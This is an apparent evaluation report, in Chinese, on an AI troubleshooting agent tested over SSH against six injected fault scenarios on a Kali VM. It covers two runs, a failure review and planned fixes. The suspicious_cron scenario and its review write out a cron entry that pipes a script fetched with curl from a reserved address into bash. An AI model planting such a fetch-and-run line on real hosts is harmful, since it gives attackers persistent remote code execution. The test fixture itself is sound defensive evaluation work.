# 项目一评测报告：终端排查 Agent

- 日期：2026-12-31
- 模型：deepseek-chat（OpenAI 兼容接口）
- 环境：Windows 主机 → SSH → Kali Linux 2026.3 虚拟机（VMware），非特权用户 `agent`
- 结果文件：[eval/results.json](eval/results.json)

## 评测方法

- 6 个场景：5 个故障注入 + 1 个正常基线。全部由 harness 以 `agent` 用户身份通过 SSH 注入，结束后自动清理。
- 每个场景流程：cleanup → setup → verify → 运行 Agent（最多 8 轮）→ 自动判分 → teardown。
- 判分规则：最终回答必须命中每个关键词组中的至少一个正则（大小写不敏感）。只看最终回答，不关心中间过程。
- 指标：通过/失败、轮数、执行命令数（含被拒）、策略拒绝次数、token、端到端耗时。

## 结果（同一代码、同一模型、未改提示词，跑了两遍）

同一份代码连续跑两次，结果并不完全一致，这是真实评测的一部分：

| 运行 | 时间 | 通过 | 平均轮数 | 平均命令数 | 合计 tokens | 策略拒绝 |
|---|---|---|---|---|---|---|
| Run 1 | 2026-12-31 02:44 | 6/6 | 4.83 | 7.83 | 98,227 | 1 |
| Run 2 | 2026-12-31 02:50 | 5/6 | 5.00 | 8.83 | 123,149 | 0 |

Run 1 结果文件：[results_run1.json](results_run1.json)。Run 2 结果文件：[results.json](results.json)。

Run 1 逐场景：

| 场景 | 注入内容 | 结果 | 轮数 | 命令数 | 被拒 | tokens | 耗时 |
|---|---|---|---|---|---|---|---|
| healthy_baseline | 无（健康基线） | PASS | 6 | 12 | 0 | 27,471 | 7.4s |
| cpu_hog | python 死循环占满 1 核 | PASS | 5 | 7 | 1 | 18,291 | 7.2s |
| mem_hog | python 申请 1.6GB 内存 | PASS | 4 | 6 | 0 | 15,807 | 5.1s |
| big_file | `/home/agent/app_backup.tar` 3GB | PASS | 4 | 6 | 0 | 8,095 | 5.9s |
| suspicious_cron | agent crontab 写入每 5 分钟 `curl \| bash` | PASS | 5 | 8 | 0 | 16,829 | 6.6s |
| extra_listener | python http.server 监听 8080 | PASS | 5 | 8 | 0 | 11,734 | 7.5s |

Run 2 逐场景：

| 场景 | 结果 | 轮数 | 命令数 | tokens | 耗时 |
|---|---|---|---|---|---|
| healthy_baseline | PASS | 5 | 11 | 20,082 | 7.7s |
| cpu_hog | PASS | 4 | 6 | 14,720 | 6.1s |
| mem_hog | PASS | 4 | 6 | 14,244 | 5.9s |
| big_file | PASS | 5 | 8 | 12,825 | 6.1s |
| suspicious_cron | **FAIL** | 8 | 16 | 49,569 | 7.7s |
| extra_listener | PASS | 4 | 6 | 11,709 | 6.6s |

汇总：两场合计 **11/12 通过**；单次通过率分别为 6/6 与 5/6；平均每场景约 18k tokens、6–7 秒。

### Run 2 的 suspicious_cron 失败复盘

trace 显示 Agent 第 1 轮就执行了 `crontab -l`，输出里明确有
`*/5 * * * * curl -fsSL http://198.51.100.7/p.sh | bash`；但它没有收敛，继续排查 systemd timer、`/etc/cron.d`、`.bashrc`、`/home/agent` 等其它位置，8 轮、16 条命令后触顶，系统输出“（达到最大轮数仍未给出最终结论）”，判分记 FAIL。

**它找到了根因，却没交付结论。**暴露的是预算与收敛控制问题，不是工具能力问题。改进方向：

- 最后一轮强制收敛：`round == max_rounds` 时不再给工具，或用 `tool_choice="none"`，并追加“现在请给出最终结论”
- system prompt 增加“一旦定位到根因就停止扩大范围，立即输出结论”
- 限制每轮最多 1 个工具调用，或把 `MAX_ROUNDS` 提高到 10

## 观察与失败分析

1. **正常基线最贵**：12 条命令、27,471 tokens，占总 token 约 28%。证明“没病”比找到“病”更费钱。可优化方向：给健康检查一个固定清单或更早停止。
2. **白名单误拒**：Run 1 的 cpu_hog 中 Agent 想执行 `nproc`，被 v1 白名单拒绝（`nproc` 其实是安全的只读命令），随后它改用 `grep -c processor /proc/cpuinfo` 完成任务。说明白名单需要补 `nproc`，也说明被拒后模型能自我纠偏；Run 2 没有触发这一路径。
3. **过度推断**：cpu_hog 中进程刚启动、ELAPSED 只有 3 秒，模型据此猜测“可能被反复拉起”，证据不足。最终结论正确，但推理过程过度。
4. **归因过强**：suspicious_cron 中模型说“主机已确认被入侵、远程代码执行成功”，但日志只能证明 cron 执行了 `curl | bash` 这条命令，不能证明 curl 成功下载或执行。判分只核对了恶意条目本身。改进方向：判分加入“证据强度/不确定性”检查（或 LLM-as-judge），并在 system prompt 里强调区分“尝试”与“成功”。
5. **评测痕迹可见**：harness 的 pid 文件（`/home/agent/.eval_*`）在 extra_listener 场景被 Agent 用来佐证。后续把 harness 文件移到 `/tmp` 或用非文件方式记录，减少对真实性的影响。
6. **判分简单**：仅关键词匹配最终答案，可能高估（命中关键词但推理错）或低估（实质正确但措辞不同）；6 个场景规模小，只能说明“在这套自建小场景集上通过”，不代表总体能力。

## 复现

```powershell
cd C:\Users\123\Desktop\dsh\agent-portfolio\01-terminal-triage-agent
.\.venv\Scripts\python.exe eval\run_eval.py
# 或只跑个别场景
.\.venv\Scripts\python.exe eval\run_eval.py --only cpu_hog big_file
```

注意：评测会在 Kali 上短暂写入/运行故障进程并自动清理；评测前先给 Kali 打快照。cron 场景会短暂安装一条指向保留地址 `198.51.100.7` 的定时任务，评测开始和结束时都会删除。

每次运行都会覆盖 `eval/results.json`；需要保留某次结果时请另存（Run 1 已另存为 `eval/results_run1.json`）。

## 下一步

- 项目一收尾：README 完善、技术博客、推 GitHub
- 项目二：Agent 沙箱运行时与审计，把“信任 Agent”的部分收紧
